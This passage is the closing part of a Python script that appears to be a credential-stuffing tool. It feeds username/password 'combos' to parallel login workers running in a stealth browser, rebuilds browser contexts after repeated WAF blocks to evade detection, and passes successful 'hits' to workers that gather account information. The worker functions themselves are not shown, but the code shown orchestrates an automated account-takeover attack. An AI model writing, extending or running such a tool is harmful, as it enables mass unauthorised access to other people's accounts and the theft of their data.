                f"({len(dm.devices)} devices, {src}).[/bold bright_green]"
            )
        except Exception as exc:
            console.print(
                f"[bold bright_yellow]  [!] DeviceManager init failed: "
                f"{type(exc).__name__}: {exc}[/bold bright_yellow]"
            )
            dm = None
    else:
        console.print(
            "[bold bright_yellow]  [*] info.py not available — "
            "hits will be saved as SESSION_ONLY.[/bold bright_yellow]"
        )

    console.print(
        "[bold bright_cyan]  [*] Launching CloakBrowser...[/bold bright_cyan]"
    )
    try:
        browser = await launch_async(headless=headless)
    except Exception as exc:
        console.print(
            f"[bold bright_red]  [!] Browser launch failed: {exc}[/bold bright_red]"
        )
        return

    num_info_workers = max(2, min(8, num_contexts))

    active_login_workers = [num_contexts]
    dashboard = LiveDashboard(combo_queue.qsize())
    dashboard.add_log(
        f"Engine online ({num_contexts} contexts, "
        f"{num_info_workers} info workers, "
        f"ctx rebuild @ {CONTEXT_REBUILD_AFTER} WAFs).",
        "cyan",
    )

    tasks = []
    try:
        with Live(dashboard.render(), refresh_per_second=12, screen=False) as live:
            for i in range(num_contexts):
                tasks.append(
                    asyncio.create_task(
                        login_worker(
                            i, combo_queue, info_queue,
                            browser, dashboard, active_login_workers,
                        )
                    )
                )
            for i in range(num_info_workers):
                tasks.append(
                    asyncio.create_task(
                        info_worker(
                            i, info_queue, combo_queue,
                            dashboard, INFO_EXECUTOR, dm, active_login_workers,
                        )
                    )
                )

            while any(not t.done() for t in tasks):
                live.update(dashboard.render())
                await asyncio.sleep(0.08)
            live.update(dashboard.render())
    finally:
        for t in tasks:
            if not t.done():
                t.cancel()
        if tasks:
            await asyncio.gather(*tasks, return_exceptions=True)
        try:
            await browser.close()
        except Exception:
            pass

    console.print("\n[bold green][+] FINISHED. Check output folder.[/bold green]")


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n[-] Stopped by user.")